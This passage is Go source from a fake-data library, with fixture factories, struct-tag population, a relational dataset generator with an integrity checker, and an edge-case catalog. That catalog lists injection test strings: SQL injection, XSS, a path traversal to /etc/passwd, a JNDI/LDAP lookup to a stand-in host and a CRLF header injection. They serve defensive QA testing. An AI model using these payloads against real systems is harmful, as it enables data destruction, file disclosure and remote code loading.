package faker

import (
	"context"
	"encoding/csv"
	"encoding/json"
	"fmt"
	"io"
	"math"
	"reflect"
	"strconv"
	"strings"
	"sync"
	"time"
)

// Unique invokes fn up to f.MaxUniqueAttempts times until it produces a value not yet seen
// within the named scope on f. Call f.ResetUnique(scope) to clear recorded values.
func Unique[V comparable](f *Faker, scope string, fn func(*Faker) V) (V, error) {
	var zero V
	if fn == nil {
		return zero, ErrInvalidConfig
	}
	if scope == "" {
		scope = "default"
	}
	f.mu.Lock()
	maxAttempts := f.maxUniqueAttempts
	f.mu.Unlock()
	if maxAttempts <= 0 {
		maxAttempts = DefaultMaxUniqueAttempts
	}

	for attempt := 0; attempt < maxAttempts; attempt++ {
		candidate := fn(f)
		f.mu.Lock()
		set, ok := f.uniqueTrackers[scope]
		if !ok {
			set = make(map[any]struct{})
			f.uniqueTrackers[scope] = set
		}
		if _, exists := set[candidate]; !exists {
			set[candidate] = struct{}{}
			f.mu.Unlock()
			return candidate, nil
		}
		f.mu.Unlock()
	}
	return zero, ErrUniquenessExhausted
}

// Optional returns a pointer to a generated value with the given probability in [0.0, 1.0],
// or nil with probability (1.0 - probability).
func Optional[V any](f *Faker, probability float64, fn func(*Faker) V) (*V, error) {
	if fn == nil {
		return nil, ErrInvalidConfig
	}
	ok, err := f.BoolWithProbability(probability)
	if err != nil {
		return nil, err
	}
	if !ok {
		return nil, nil
	}
	val := fn(f)
	return &val, nil
}

// BuilderFunc constructs a single synthetic model instance of type T given a record-scoped Faker
// and a 1-based sequence number.
type BuilderFunc[T any] func(f *Faker, seq int) (T, error)

// TraitFunc mutates or enriches a generated model instance of type T.
type TraitFunc[T any] func(f *Faker, seq int, item *T) error

// Factory builds typed domain fixtures with reusable named traits, ad-hoc overrides,
// sequential generation, and deterministic parallel batch generation.
type Factory[T any] struct {
	faker        *Faker
	builder      BuilderFunc[T]
	traits       map[string]TraitFunc[T]
	activeTraits []string
	overrides    []TraitFunc[T]
	seqMu        sync.Mutex
	seqCounter   int
}

// NewFactory creates a typed Factory[T] bound to f and builder.
func NewFactory[T any](f *Faker, builder BuilderFunc[T]) (*Factory[T], error) {
	if f == nil || builder == nil {
		return nil, ErrInvalidFactory
	}
	return &Factory[T]{
		faker:   f,
		builder: builder,
		traits:  make(map[string]TraitFunc[T]),
	}, nil
}

// WithTrait registers a named trait modifier on the Factory and returns the same Factory for chaining.
func (fac *Factory[T]) WithTrait(name string, fn TraitFunc[T]) *Factory[T] {
	clean := strings.TrimSpace(name)
	if clean != "" && fn != nil {
		fac.traits[clean] = fn
	}
	return fac
}

// ApplyTraits returns a shallow clone of the Factory configured to apply the specified named traits
// in order after the base builder runs.
func (fac *Factory[T]) ApplyTraits(names ...string) (*Factory[T], error) {
	active := make([]string, 0, len(fac.activeTraits)+len(names))
	active = append(active, fac.activeTraits...)
	for _, raw := range names {
		name := strings.TrimSpace(raw)
		if name == "" {
			continue
		}
		if _, ok := fac.traits[name]; !ok {
			return nil, fmt.Errorf("%w: %s", ErrUnknownTrait, name)
		}
		active = append(active, name)
	}
	overrides := make([]TraitFunc[T], len(fac.overrides))
	copy(overrides, fac.overrides)
	return &Factory[T]{
		faker:        fac.faker,
		builder:      fac.builder,
		traits:       fac.traits,
		activeTraits: active,
		overrides:    overrides,
	}, nil
}

// WithOverride returns a shallow clone of the Factory with an additional override callback applied
// after all active traits.
func (fac *Factory[T]) WithOverride(fn TraitFunc[T]) *Factory[T] {
	overrides := make([]TraitFunc[T], len(fac.overrides), len(fac.overrides)+1)
	copy(overrides, fac.overrides)
	if fn != nil {
		overrides = append(overrides, fn)
	}
	active := make([]string, len(fac.activeTraits))
	copy(active, fac.activeTraits)
	return &Factory[T]{
		faker:        fac.faker,
		builder:      fac.builder,
		traits:       fac.traits,
		activeTraits: active,
		overrides:    overrides,
	}
}

func (fac *Factory[T]) buildRecord(recordIndex int) (T, error) {
	var zero T
	seq := recordIndex + 1
	recFaker := fac.faker.Fork(uint64(recordIndex))
	item, err := fac.builder(recFaker, seq)
	if err != nil {
		return zero, err
	}
	for _, tName := range fac.activeTraits {
		fn, ok := fac.traits[tName]
		if !ok {
			return zero, fmt.Errorf("%w: %s", ErrUnknownTrait, tName)
		}
		if err := fn(recFaker, seq, &item); err != nil {
			return zero, err
		}
	}
	for _, ov := range fac.overrides {
		if err := ov(recFaker, seq, &item); err != nil {
			return zero, err
		}
	}
	return item, nil
}

// MakeOne builds a single instance of T using the next sequence index on this Factory.
func (fac *Factory[T]) MakeOne(ctx context.Context) (T, error) {
	var zero T
	if ctx != nil {
		if err := ctx.Err(); err != nil {
			return zero, err
		}
	}
	fac.seqMu.Lock()
	idx := fac.seqCounter
	fac.seqCounter++
	fac.seqMu.Unlock()
	return fac.buildRecord(idx)
}

// Make builds a slice of count instances of T sequentially. Because each record i uses
// fac.faker.Fork(uint64(i)), Make(ctx, count) and MakeParallel(ctx, count, workers) produce
// bit-identical slices for the same base Faker.
func (fac *Factory[T]) Make(ctx context.Context, count int) ([]T, error) {
	if count < 0 || count > fac.faker.MaxBatchSize() {
		return nil, ErrBatchLimitExceeded
	}
	if count == 0 {
		return []T{}, nil
	}
	out := make([]T, count)
	for i := 0; i < count; i++ {
		if ctx != nil && (i&63 == 0) {
			if err := ctx.Err(); err != nil {
				return nil, err
			}
		}
		item, err := fac.buildRecord(i)
		if err != nil {
			return nil, err
		}
		out[i] = item
	}
	return out, nil
}

// MakeParallel builds count instances of T across workers goroutines using per-record forked
// PRNG streams (fac.faker.Fork(uint64(i))). The resulting slice is 100% deterministic and
// identical to Make(ctx, count) regardless of worker count or goroutine scheduling.
func (fac *Factory[T]) MakeParallel(ctx context.Context, count int, workers int) ([]T, error) {
	if count < 0 || count > fac.faker.MaxBatchSize() {
		return nil, ErrBatchLimitExceeded
	}
	if count == 0 {
		return []T{}, nil
	}
	if workers <= 1 || count == 1 {
		return fac.Make(ctx, count)
	}
	if workers > count {
		workers = count
	}
	if workers > 128 {
		workers = 128
	}

	out := make([]T, count)
	var (
		wg       sync.WaitGroup
		errOnce  sync.Once
		firstErr error
	)

	chunkSize := (count + workers - 1) / workers
	for w := 0; w < workers; w++ {
		start := w * chunkSize
		if start >= count {
			break
		}
		end := start + chunkSize
		if end > count {
			end = count
		}
		wg.Add(1)
		go func(lo, hi int) {
			defer wg.Done()
			for i := lo; i < hi; i++ {
				if ctx != nil && (i&31 == 0) {
					if err := ctx.Err(); err != nil {
						errOnce.Do(func() { firstErr = err })
						return
					}
				}
				item, err := fac.buildRecord(i)
				if err != nil {
					errOnce.Do(func() { firstErr = err })
					return
				}
				out[i] = item
			}
		}(start, end)
	}
	wg.Wait()
	if firstErr != nil {
		return nil, firstErr
	}
	return out, nil
}

// Struct-tag reflection population cache
type structFieldRule struct {
	index     int
	skip      bool
	ruleName  string
	ruleArg   string
	sliceLen  int
	intMin    int64
	intMax    int64
	floatMin  float64
	floatMax  float64
	oneOfOpts []string
}

type structPlan struct {
	fields []structFieldRule
}

var structPlanCache sync.Map // map[reflect.Type]*structPlan

// Populate fills exported fields of a non-nil struct pointer dst using `faker:"..."` struct tags
// or sensible type defaults when untagged. Struct reflection plans are compiled once per type
// and cached for high throughput.
func (f *Faker) Populate(dst any) error {
	if dst == nil {
		return ErrInvalidTarget
	}
	rv := reflect.ValueOf(dst)
	if rv.Kind() != reflect.Ptr || rv.IsNil() {
		return ErrInvalidTarget
	}
	elem := rv.Elem()
	if elem.Kind() != reflect.Struct {
		return ErrInvalidTarget
	}
	return f.populateStructValue(elem, 0)
}

func (f *Faker) populateStructValue(sv reflect.Value, depth int) error {
	if depth > 8 {
		return nil
	}
	st := sv.Type()
	plan, err := getOrCompileStructPlan(st)
	if err != nil {
		return err
	}

	for _, rule := range plan.fields {
		if rule.skip {
			continue
		}
		fv := sv.Field(rule.index)
		if !fv.CanSet() {
			continue
		}
		if err := f.populateFieldValue(fv, rule, depth); err != nil {
			return err
		}
	}
	return nil
}

func getOrCompileStructPlan(st reflect.Type) (*structPlan, error) {
	if cached, ok := structPlanCache.Load(st); ok {
		return cached.(*structPlan), nil
	}
	numFields := st.NumField()
	rules := make([]structFieldRule, 0, numFields)
	for i := 0; i < numFields; i++ {
		sf := st.Field(i)
		if sf.PkgPath != "" { // unexported
			continue
		}
		tag := strings.TrimSpace(sf.Tag.Get("faker"))
		if tag == "-" {
			rules = append(rules, structFieldRule{index: i, skip: true})
			continue
		}
		rule, err := parseStructFieldRule(i, tag)
		if err != nil {
			return nil, err
		}
		rules = append(rules, rule)
	}
	plan := &structPlan{fields: rules}
	structPlanCache.Store(st, plan)
	return plan, nil
}

func parseStructFieldRule(index int, tag string) (structFieldRule, error) {
	rule := structFieldRule{
		index:    index,
		sliceLen: 2,
		intMin:   1,
		intMax:   1000,
		floatMin: 1.0,
		floatMax: 1000.0,
	}
	if tag == "" {
		return rule, nil
	}

	name := tag
	arg := ""
	if colon := strings.IndexByte(tag, ':'); colon >= 0 {
		name = strings.TrimSpace(tag[:colon])
		arg = strings.TrimSpace(tag[colon+1:])
	}
	rule.ruleName = name
	rule.ruleArg = arg

	switch name {
	case "int":
		if arg == "" {
			return rule, ErrUnsupportedTag
		}
		parts := strings.Split(arg, ",")
		if len(parts) != 2 {
			return rule, ErrUnsupportedTag
		}
		lo, err1 := strconv.ParseInt(strings.TrimSpace(parts[0]), 10, 64)
		hi, err2 := strconv.ParseInt(strings.TrimSpace(parts[1]), 10, 64)
		if err1 != nil || err2 != nil || lo > hi {
			return rule, ErrUnsupportedTag
		}
		rule.intMin = lo
		rule.intMax = hi
	case "float":
		if arg == "" {
			return rule, ErrUnsupportedTag
		}
		parts := strings.Split(arg, ",")
		if len(parts) != 2 {
			return rule, ErrUnsupportedTag
		}
		lo, err1 := strconv.ParseFloat(strings.TrimSpace(parts[0]), 64)
		hi, err2 := strconv.ParseFloat(strings.TrimSpace(parts[1]), 64)
		if err1 != nil || err2 != nil || lo > hi || math.IsNaN(lo) || math.IsNaN(hi) {
			return rule, ErrUnsupportedTag
		}
		rule.floatMin = lo
		rule.floatMax = hi
	case "oneof":
		if arg == "" {
			return rule, ErrUnsupportedTag
		}
		rawOpts := strings.Split(arg, ",")
		opts := make([]string, 0, len(rawOpts))
		for _, o := range rawOpts {
			trimmed := strings.TrimSpace(o)
			if trimmed != "" {
				opts = append(opts, trimmed)
			}
		}
		if len(opts) == 0 {
			return rule, ErrUnsupportedTag
		}
		rule.oneOfOpts = opts
	case "sentence", "words", "slice":
		if arg != "" {
			n, err := strconv.Atoi(arg)
			if err != nil || n <= 0 || n > 128 {
				return rule, ErrUnsupportedTag
			}
			rule.sliceLen = n
		}
	case "pattern", "template":
		if arg == "" {
			return rule, ErrUnsupportedTag
		}
	}
	return rule, nil
}

func (f *Faker) populateFieldValue(fv reflect.Value, rule structFieldRule, depth int) error {
	// Handle pointers
	if fv.Kind() == reflect.Ptr {
		elemType := fv.Type().Elem()
		ptrVal := reflect.New(elemType)
		if err := f.populateFieldValue(ptrVal.Elem(), rule, depth+1); err != nil {
			return err
		}
		fv.Set(ptrVal)
		return nil
	}

	// Handle time.Time directly
	if fv.Type() == reflect.TypeOf(time.Time{}) {
		switch rule.ruleName {
		case "", "past_time":
			fv.Set(reflect.ValueOf(f.PastTime(365 * 24 * time.Hour)))
			return nil
		case "future_time":
			fv.Set(reflect.ValueOf(f.FutureTime(365 * 24 * time.Hour)))
			return nil
		case "ref_time":
			fv.Set(reflect.ValueOf(f.ReferenceTime()))
			return nil
		default:
			return fmt.Errorf("%w: %s", ErrUnsupportedTag, rule.ruleName)
		}
	}

	// Handle nested structs
	if fv.Kind() == reflect.Struct {
		return f.populateStructValue(fv, depth+1)
	}

	// Handle slices
	if fv.Kind() == reflect.Slice {
		count := rule.sliceLen
		if count <= 0 {
			count = 2
		}
		sliceVal := reflect.MakeSlice(fv.Type(), count, count)
		elemRule := rule
		if elemRule.ruleName == "slice" || elemRule.ruleName == "words" {
			elemRule.ruleName = ""
		}
		for i := 0; i < count; i++ {
			if err := f.populateFieldValue(sliceVal.Index(i), elemRule, depth+1); err != nil {
				return err
			}
		}
		fv.Set(sliceVal)
		return nil
	}

	// Handle explicit ruleName
	if rule.ruleName != "" {
		return f.applyNamedTagRule(fv, rule)
	}

	// Default untagged generation by kind
	switch fv.Kind() {
	case reflect.String:
		fv.SetString(f.Word())
	case reflect.Bool:
		fv.SetBool(f.Bool())
	case reflect.Int, reflect.Int8, reflect.Int16, reflect.Int32, reflect.Int64:
		v, _ := f.Int64Range(1, 1000)
		fv.SetInt(v)
	case reflect.Uint, reflect.Uint8, reflect.Uint16, reflect.Uint32, reflect.Uint64:
		v, _ := f.Uint64Range(1, 1000)
		fv.SetUint(v)
	case reflect.Float32, reflect.Float64:
		v, _ := f.Float64Precision(1.0, 1000.0, 2)
		fv.SetFloat(v)
	}
	return nil
}

func (f *Faker) applyNamedTagRule(fv reflect.Value, rule structFieldRule) error {
	switch rule.ruleName {
	case "int":
		v, err := f.Int64Range(rule.intMin, rule.intMax)
		if err != nil {
			return err
		}
		switch fv.Kind() {
		case reflect.Int, reflect.Int8, reflect.Int16, reflect.Int32, reflect.Int64:
			fv.SetInt(v)
			return nil
		case reflect.Uint, reflect.Uint8, reflect.Uint16, reflect.Uint32, reflect.Uint64:
			if v < 0 {
				v = 0
			}
			fv.SetUint(uint64(v))
			return nil
		default:
			return ErrUnsupportedTag
		}
	case "float":
		v, err := f.Float64Precision(rule.floatMin, rule.floatMax, 2)
		if err != nil {
			return err
		}
		if fv.Kind() == reflect.Float32 || fv.Kind() == reflect.Float64 {
			fv.SetFloat(v)
			return nil
		}
		return ErrUnsupportedTag
	case "bool":
		if fv.Kind() == reflect.Bool {
			fv.SetBool(f.Bool())
			return nil
		}
		return ErrUnsupportedTag
	case "oneof":
		choice, err := Pick(f, rule.oneOfOpts)
		if err != nil {
			return err
		}
		if fv.Kind() == reflect.String {
			fv.SetString(choice)
			return nil
		}
		return ErrUnsupportedTag
	case "pattern":
		if fv.Kind() == reflect.String {
			fv.SetString(f.Bothify(rule.ruleArg))
			return nil
		}
		return ErrUnsupportedTag
	case "template":
		if fv.Kind() == reflect.String {
			fv.SetString(f.Template(rule.ruleArg))
			return nil
		}
		return ErrUnsupportedTag
	}

	// String-oriented built-in or custom provider rules
	var strVal string
	switch rule.ruleName {
	case "first_name":
		strVal = f.FirstName()
	case "last_name":
		strVal = f.LastName()
	case "full_name":
		strVal = f.FullName()
	case "username":
		strVal = f.Username()
	case "safe_email", "email":
		strVal = f.SafeEmail()
	case "safe_domain", "domain":
		strVal = f.SafeDomain()
	case "phone_e164", "phone":
		strVal = f.PhoneE164()
	case "phone_national":
		strVal = f.PhoneNational()
	case "street":
		strVal = f.Address().StreetAddress
	case "city":
		strVal = f.City()
	case "region", "state":
		strVal = f.Region()
	case "postal_code", "zip":
		strVal = f.PostalCode()
	case "country":
		strVal = f.Country()
	case "country_code":
		strVal = f.CountryCode()
	case "uuid_v4", "uuid":
		strVal = f.UUIDv4()
	case "uuid_v7":
		strVal = f.UUIDv7(time.Time{})
	case "ulid":
		strVal = f.ULID(time.Time{})
	case "ipv4", "safe_ipv4":
		strVal = f.SafeIPv4()
	case "private_ipv4":
		strVal = f.PrivateIPv4()
	case "ipv6":
		strVal = f.IPv6()
	case "mac":
		strVal = f.MACAddress()
	case "url":
		strVal = f.URL()
	case "slug":
		strVal = f.Slug(3)
	case "user_agent":
		strVal = f.UserAgent()
	case "company":
		strVal = f.CompanyName()
	case "job_title":
		strVal = f.JobTitle()
	case "department":
		strVal = f.Department()
	case "industry":
		strVal = f.Industry()
	case "sku":
		strVal = f.Bothify("SKU-???-####")
	case "currency":
		strVal = f.CurrencyCode()
	case "word":
		strVal = f.Word()
	case "sentence":
		wc := rule.sliceLen
		if rule.ruleArg == "" {
			wc = 6
		}
		strVal = f.Sentence(wc)
	case "paragraph":
		strVal = f.Paragraph(3)
	case "semver":
		strVal = f.SemVer()
	case "git_sha":
		strVal = f.GitCommitSHA()
	case "iban":
		strVal = f.TestIBAN("")
	case "ssn":
		strVal = f.TestSSN()
	default:
		customVal, err := f.GenerateCustom(rule.ruleName)
		if err != nil {
			return fmt.Errorf("%w: %s", ErrUnsupportedTag, rule.ruleName)
		}
		rv := reflect.ValueOf(customVal)
		if rv.IsValid() && rv.Type().AssignableTo(fv.Type()) {
			fv.Set(rv)
			return nil
		}
		if fv.Kind() == reflect.String {
			fv.SetString(fmt.Sprint(customVal))
			return nil
		}
		return fmt.Errorf("%w: %s", ErrUnsupportedTag, rule.ruleName)
	}

	if fv.Kind() != reflect.String {
		return fmt.Errorf("%w: %s requires string field", ErrUnsupportedTag, rule.ruleName)
	}
	fv.SetString(strVal)
	return nil
}

// Relational Dataset Graph Generation

// DepartmentRecord represents a company department within a RelationalDataset.
type DepartmentRecord struct {
	ID        string `json:"id"`
	CompanyID string `json:"company_id"`
	Name      string `json:"name"`
	Code      string `json:"code"`
}

// EmployeeRecord represents an employee linked to a CompanyRecord, DepartmentRecord, and optional manager.
type EmployeeRecord struct {
	ID           string    `json:"id"`
	CompanyID    string    `json:"company_id"`
	DepartmentID string    `json:"department_id"`
	ManagerID    string    `json:"manager_id,omitempty"`
	FullName     string    `json:"full_name"`
	Email        string    `json:"email"`
	JobTitle     string    `json:"job_title"`
	Role         string    `json:"role"`
	HiredAt      time.Time `json:"hired_at"`
}

// CustomerRecord represents a customer associated with a CompanyRecord.
type CustomerRecord struct {
	ID        string         `json:"id"`
	CompanyID string         `json:"company_id"`
	FullName  string         `json:"full_name"`
	Email     string         `json:"email"`
	Phone     string         `json:"phone"`
	Tier      string         `json:"tier"`
	Address   AddressProfile `json:"address"`
	CreatedAt time.Time      `json:"created_at"`
}

// DatasetSpec configures entity counts for BuildRelationalDataset.
type DatasetSpec struct {
	Companies            int
	DepartmentsPerCompany int
	EmployeesPerCompany  int
	CustomersPerCompany  int
	Products             int
	OrdersPerCustomer    int
}

// DefaultDatasetSpec returns a balanced multi-entity relational dataset specification.
func DefaultDatasetSpec() DatasetSpec {
	return DatasetSpec{
		Companies:             3,
		DepartmentsPerCompany: 3,
		EmployeesPerCompany:   6,
		CustomersPerCompany:   5,
		Products:              12,
		OrdersPerCustomer:     2,
	}
}

// RelationalDataset holds a complete, referentially consistent graph of synthetic business entities.
type RelationalDataset struct {
	Seed        uint64             `json:"seed"`
	Locale      string             `json:"locale"`
	GeneratedAt time.Time          `json:"generated_at"`
	Companies   []CompanyProfile   `json:"companies"`
	Departments []DepartmentRecord `json:"departments"`
	Employees   []EmployeeRecord   `json:"employees"`
	Customers   []CustomerRecord   `json:"customers"`
	Products    []ProductRecord    `json:"products"`
	Orders      []OrderRecord      `json:"orders"`
	Invoices    []InvoiceRecord    `json:"invoices"`
}

// BuildRelationalDataset constructs a multi-entity RelationalDataset where all foreign keys,
// hierarchy links, line item product references, and invoice totals are referentially consistent.
func BuildRelationalDataset(ctx context.Context, f *Faker, spec DatasetSpec) (*RelationalDataset, error) {
	if f == nil {
		return nil, ErrInvalidConfig
	}
	if spec.Companies <= 0 {
		spec.Companies = 2
	}
	if spec.DepartmentsPerCompany <= 0 {
		spec.DepartmentsPerCompany = 2
	}
	if spec.EmployeesPerCompany <= 0 {
		spec.EmployeesPerCompany = 4
	}
	if spec.CustomersPerCompany <= 0 {
		spec.CustomersPerCompany = 3
	}
	if spec.Products <= 0 {
		spec.Products = 8
	}
	if spec.OrdersPerCustomer <= 0 {
		spec.OrdersPerCustomer = 2
	}

	totalEntities := spec.Companies +
		spec.Companies*spec.DepartmentsPerCompany +
		spec.Companies*spec.EmployeesPerCompany +
		spec.Companies*spec.CustomersPerCompany +
		spec.Products +
		spec.Companies*spec.CustomersPerCompany*spec.OrdersPerCustomer*2
	if totalEntities > f.MaxBatchSize() {
		return nil, ErrBatchLimitExceeded
	}

	ds := &RelationalDataset{
		Seed:        f.InitialSeed(),
		Locale:      f.Locale(),
		GeneratedAt: f.ReferenceTime(),
		Companies:   make([]CompanyProfile, 0, spec.Companies),
		Departments: make([]DepartmentRecord, 0, spec.Companies*spec.DepartmentsPerCompany),
		Employees:   make([]EmployeeRecord, 0, spec.Companies*spec.EmployeesPerCompany),
		Customers:   make([]CustomerRecord, 0, spec.Companies*spec.CustomersPerCompany),
		Products:    make([]ProductRecord, 0, spec.Products),
		Orders:      make([]OrderRecord, 0, spec.Companies*spec.CustomersPerCompany*spec.OrdersPerCustomer),
		Invoices:    make([]InvoiceRecord, 0, spec.Companies*spec.CustomersPerCompany*spec.OrdersPerCustomer),
	}

	// 1. Products catalog
	for p := 0; p < spec.Products; p++ {
		if ctx != nil && (p&31 == 0) {
			if err := ctx.Err(); err != nil {
				return nil, err
			}
		}
		prod := f.Product()
		prod.SKU = fmt.Sprintf("SKU-%04d-%s", p+1, f.Letterify("???"))
		ds.Products = append(ds.Products, prod)
	}

	tiers := []string{"standard", "growth", "enterprise"}
	roles := []string{"executive", "manager", "engineer", "analyst"}

	// 2. Companies, Departments, Employees, Customers, Orders, Invoices
	for cIdx := 0; cIdx < spec.Companies; cIdx++ {
		if ctx != nil {
			if err := ctx.Err(); err != nil {
				return nil, err
			}
		}
		comp := f.B2BCompany()
		comp.Domain = fmt.Sprintf("%s-%d.example.com", asciiSlugToken(comp.Name), cIdx+1)
		ds.Companies = append(ds.Companies, comp)

		compDepts := make([]DepartmentRecord, 0, spec.DepartmentsPerCompany)
		for dIdx := 0; dIdx < spec.DepartmentsPerCompany; dIdx++ {
			dept := DepartmentRecord{
				ID:        f.UUIDv4(),
				CompanyID: comp.ID,
				Name:      f.Department(),
				Code:      fmt.Sprintf("DEPT-%02d-%02d", cIdx+1, dIdx+1),
			}
			compDepts = append(compDepts, dept)
			ds.Departments = append(ds.Departments, dept)
		}

		var companyManagerID string
		for eIdx := 0; eIdx < spec.EmployeesPerCompany; eIdx++ {
			dept := compDepts[eIdx%len(compDepts)]
			person := f.Person()
			email, _ := f.EmailWithDomain(comp.Domain)
			role := roles[eIdx%len(roles)]
			mgrID := ""
			if eIdx == 0 {
				role = "executive"
			} else {
				mgrID = companyManagerID
			}
			emp := EmployeeRecord{
				ID:           f.UUIDv4(),
				CompanyID:    comp.ID,
				DepartmentID: dept.ID,
				ManagerID:    mgrID,
				FullName:     person.FullName,
				Email:        email,
				JobTitle:     person.JobTitle,
				Role:         role,
				HiredAt:      f.PastTime(3 * 365 * 24 * time.Hour),
			}
			if eIdx == 0 {
				companyManagerID = emp.ID
			}
			ds.Employees = append(ds.Employees, emp)
		}

		for custIdx := 0; custIdx < spec.CustomersPerCompany; custIdx++ {
			person := f.Person()
			cust := CustomerRecord{
				ID:        f.UUIDv4(),
				CompanyID: comp.ID,
				FullName:  person.FullName,
				Email:     person.Email,
				Phone:     person.PhoneE164,
				Tier:      tiers[custIdx%len(tiers)],
				Address:   f.Address(),
				CreatedAt: f.PastTime(180 * 24 * time.Hour),
			}
			ds.Customers = append(ds.Customers, cust)

			for oIdx := 0; oIdx < spec.OrdersPerCustomer; oIdx++ {
				itemCount := int(f.nextUint64N(3)) + 1
				items := make([]OrderLineItem, itemCount)
				var subtotal int64
				for i := 0; i < itemCount; i++ {
					prod := ds.Products[int(f.nextUint64N(uint64(len(ds.Products))))]
					qty := int(f.nextUint64N(4)) + 1
					lineTotal := int64(qty) * prod.PriceCents
					subtotal += lineTotal
					items[i] = OrderLineItem{
						ProductID:      prod.ID,
						SKU:            prod.SKU,
						ProductName:    prod.Name,
						Quantity:       qty,
						UnitPriceCents: prod.PriceCents,
						LineTotalCents: lineTotal,
					}
				}
				tax := (subtotal * 8) / 100
				statuses := []string{"pending", "paid", "fulfilled", "shipped"}
				orderTime := cust.CreatedAt.Add(time.Duration(oIdx+1) * 24 * time.Hour)
				ord := OrderRecord{
					ID:            f.UUIDv4(),
					OrderNumber:   fmt.Sprintf("ORD-%03d-%04d", cIdx+1, len(ds.Orders)+1),
					CustomerID:    cust.ID,
					Currency:      f.CurrencyCode(),
					Status:        statuses[f.nextUint64N(uint64(len(statuses)))],
					Items:         items,
					SubtotalCents: subtotal,
					TaxCents:      tax,
					TotalCents:    subtotal + tax,
					CreatedAt:     orderTime,
				}
				ds.Orders = append(ds.Orders, ord)

				inv := f.Invoice(ord)
				inv.InvoiceNumber = fmt.Sprintf("INV-%03d-%04d", cIdx+1, len(ds.Invoices)+1)
				ds.Invoices = append(ds.Invoices, inv)
			}
		}
	}

	return ds, nil
}

// VerifyIntegrity validates all foreign-key references, hierarchy invariants, line-item math,
// and temporal ordering across the RelationalDataset.
func (ds *RelationalDataset) VerifyIntegrity() error {
	if ds == nil {
		return ErrDatasetIntegrity
	}
	companies := make(map[string]struct{}, len(ds.Companies))
	for _, c := range ds.Companies {
		if c.ID == "" {
			return fmt.Errorf("%w: empty company ID", ErrDatasetIntegrity)
		}
		companies[c.ID] = struct{}{}
	}

	depts := make(map[string]string, len(ds.Departments)) // deptID -> companyID
	for _, d := range ds.Departments {
		if _, ok := companies[d.CompanyID]; !ok {
			return fmt.Errorf("%w: department %s references unknown company %s", ErrDatasetIntegrity, d.ID, d.CompanyID)
		}
		depts[d.ID] = d.CompanyID
	}

	empCompanies := make(map[string]string, len(ds.Employees))
	for _, e := range ds.Employees {
		if _, ok := companies[e.CompanyID]; !ok {
			return fmt.Errorf("%w: employee %s references unknown company %s", ErrDatasetIntegrity, e.ID, e.CompanyID)
		}
		deptComp, ok := depts[e.DepartmentID]
		if !ok || deptComp != e.CompanyID {
			return fmt.Errorf("%w: employee %s department mismatch", ErrDatasetIntegrity, e.ID)
		}
		if e.ManagerID == e.ID {
			return fmt.Errorf("%w: employee %s is self-manager", ErrDatasetIntegrity, e.ID)
		}
		empCompanies[e.ID] = e.CompanyID
	}
	for _, e := range ds.Employees {
		if e.ManagerID != "" {
			mgrComp, ok := empCompanies[e.ManagerID]
			if !ok || mgrComp != e.CompanyID {
				return fmt.Errorf("%w: employee %s manager %s not in same company", ErrDatasetIntegrity, e.ID, e.ManagerID)
			}
		}
	}

	customers := make(map[string]CustomerRecord, len(ds.Customers))
	for _, c := range ds.Customers {
		if _, ok := companies[c.CompanyID]; !ok {
			return fmt.Errorf("%w: customer %s references unknown company %s", ErrDatasetIntegrity, c.ID, c.CompanyID)
		}
		customers[c.ID] = c
	}

	products := make(map[string]ProductRecord, len(ds.Products))
	for _, p := range ds.Products {
		products[p.ID] = p
	}

	orders := make(map[string]OrderRecord, len(ds.Orders))
	for _, o := range ds.Orders {
		cust, ok := customers[o.CustomerID]
		if !ok {
			return fmt.Errorf("%w: order %s references unknown customer %s", ErrDatasetIntegrity, o.ID, o.CustomerID)
		}
		if o.CreatedAt.Before(cust.CreatedAt) {
			return fmt.Errorf("%w: order %s created before customer %s", ErrDatasetIntegrity, o.ID, cust.ID)
		}
		var sum int64
		for _, item := range o.Items {
			prod, ok := products[item.ProductID]
			if !ok {
				return fmt.Errorf("%w: order %s references unknown product %s", ErrDatasetIntegrity, o.ID, item.ProductID)
			}
			if item.UnitPriceCents != prod.PriceCents || item.LineTotalCents != int64(item.Quantity)*item.UnitPriceCents {
				return fmt.Errorf("%w: order %s line item price mismatch", ErrDatasetIntegrity, o.ID)
			}
			sum += item.LineTotalCents
		}
		if sum != o.SubtotalCents || o.SubtotalCents+o.TaxCents != o.TotalCents {
			return fmt.Errorf("%w: order %s total math mismatch", ErrDatasetIntegrity, o.ID)
		}
		orders[o.ID] = o
	}

	for _, inv := range ds.Invoices {
		ord, ok := orders[inv.OrderID]
		if !ok {
			return fmt.Errorf("%w: invoice %s references unknown order %s", ErrDatasetIntegrity, inv.ID, inv.OrderID)
		}
		if inv.CustomerID != ord.CustomerID || inv.AmountDueCents != ord.TotalCents || inv.DueAt.Before(inv.IssuedAt) {
			return fmt.Errorf("%w: invoice %s inconsistent with order %s", ErrDatasetIntegrity, inv.ID, ord.ID)
		}
	}

	return nil
}

// Controlled Edge-Case & Adversarial QA Fixtures

// EdgeCaseCatalog provides deterministic boundary, Unicode, temporal, and parser-stress strings
// for negative and adversarial QA testing.
type EdgeCaseCatalog struct {
	BoundaryStrings  []string    `json:"boundary_strings"`
	UnicodeStrings   []string    `json:"unicode_strings"`
	InjectionStrings []string    `json:"injection_strings"`
	WhitespaceCases  []string    `json:"whitespace_cases"`
	SpecialTimestamps []time.Time `json:"special_timestamps"`
	NumericInt64     []int64     `json:"numeric_int64"`
	NumericFloat64   []float64   `json:"numeric_float64"`
}

// EdgeCases returns a comprehensive EdgeCaseCatalog for boundary, Unicode, and negative-path testing.
func (f *Faker) EdgeCases() EdgeCaseCatalog {
	return EdgeCaseCatalog{
		BoundaryStrings: []string{
			"",
			"a",
			strings.Repeat("x", 255),
			strings.Repeat("y", 256),
			strings.Repeat("z", 4096),
		},
		UnicodeStrings: []string{
			"Renée Sørensen-Müller",
			"東京都渋谷区神南 1-19-11",
			"مرحبا بالعالم — RTL Bidirectional Text",
			"e\u0301cole (NFD combining acute accent)",
			"👩🏽‍🔬🚀✨ Zero-Width Joiner Emoji Sequence",
			"Iñtërnâtiônàlizætiøn☃💩",
		},
		InjectionStrings: []string{
			"'; DROP TABLE users; --",
			"\" OR \"1\"=\"1",
			"<script>alert('xss')</script>",
			"../../../etc/passwd",
			"${jndi:ldap://example.com/a}",
			"%00%0d%0aSet-Cookie:malicious=1",
		},
		WhitespaceCases: []string{
			" ",
			"\t\r\n",
			"   leading and trailing   ",
			"internal\u00a0non-breaking\u200bzero-width",
		},
		SpecialTimestamps: []time.Time{
			time.Date(1970, 1, 1, 0, 0, 0, 0, time.UTC),
			time.Date(2000, 2, 29, 12, 0, 0, 0, time.UTC),
			time.Date(2024, 2, 29, 23, 59, 59, 999999999, time.UTC),
